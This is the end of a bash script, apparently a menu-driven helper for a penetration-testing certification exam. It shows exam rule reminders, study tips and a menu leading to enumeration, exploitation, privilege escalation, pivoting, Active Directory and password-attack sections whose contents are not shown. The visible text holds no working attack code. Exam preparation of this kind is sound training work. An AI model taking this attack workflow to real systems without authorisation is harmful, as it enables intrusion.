  warn "No Metasploit modules (msfconsole) except on ONE target"
  warn "msfvenom for payload generation is ALWAYS allowed"
  echo ""
  echo -e "  ${GRN}━━━ HUSKY HACKER EXAM TIPS ━━━${RST}"
  tip "Take notes + screenshots AS YOU GO — don't wait"
  tip "Stuck? Move to the next target, come back later"
  tip "Manage your time: ~4 hours per standalone, ~6 for AD set"
  tip "Sleep if you need to — 24 hours is long enough"
  tip "Run husky-privesc on every foothold — it catches what you miss"
  echo ""
  echo -e "  ${CYN}\"Trust the process. Enumerate. Exploit. Escalate. Chug Monster. Repeat.\"${RST}"
  echo -e "  ${CYN}\"The pack runs on caffeine and pure chaos. LFG 🐺⚡\" — TheHuskyHacker${RST}"
  pause
}

# ── MAIN MENU ──────────────────────────────────────────────────────────────
main_menu() {
  while true; do
    banner
    echo -e "  ${BLD}${WHT}What are we hunting today? Monster fueled, husky approved. 🐺⚡${RST}\n"
    echo -e "  ${GRN}[1]${RST}  🔍 Enumeration"
    echo -e "  ${GRN}[2]${RST}  💥 Exploitation"
    echo -e "  ${GRN}[3]${RST}  ⬆️  Privilege Escalation"
    echo -e "  ${GRN}[4]${RST}  🔀 Pivoting & Tunneling"
    echo -e "  ${GRN}[5]${RST}  🏰 Active Directory"
    echo -e "  ${GRN}[6]${RST}  🔑 Password Attacks"
    echo -e "  ${GRN}[7]${RST}  📦 File Transfers"
    echo -e "  ${GRN}[8]${RST}  🎯 Quick Reference"
    echo -e "  ${RED}[q]${RST}  🚪 Back to the den"
    echo ""
    read -rp "  → " choice
    case "$choice" in
      1) phase_enum     ;;
      2) phase_exploit  ;;
      3) phase_privesc  ;;
      4) phase_pivot    ;;
      5) phase_ad       ;;
      6) phase_passwords;;
      7) phase_transfers;;
      8) quick_ref      ;;
      q|Q)
        echo ""
        echo -e "  ${CYN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RST}"
        echo -e "  ${BLD}${WHT}  The hunt is never over. Stay caffeinated. Stay dangerous. 🐺⚡${RST}"
        echo -e "  ${DIM}  github.com/TheHuskyHacker | oscpguide.com${RST}"
        echo -e "  ${CYN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RST}"
        echo ""
        exit 0 ;;
      *) echo -e "\n  ${RED}Invalid choice${RST}"; sleep 0.5 ;;
    esac
  done
}

main_menu
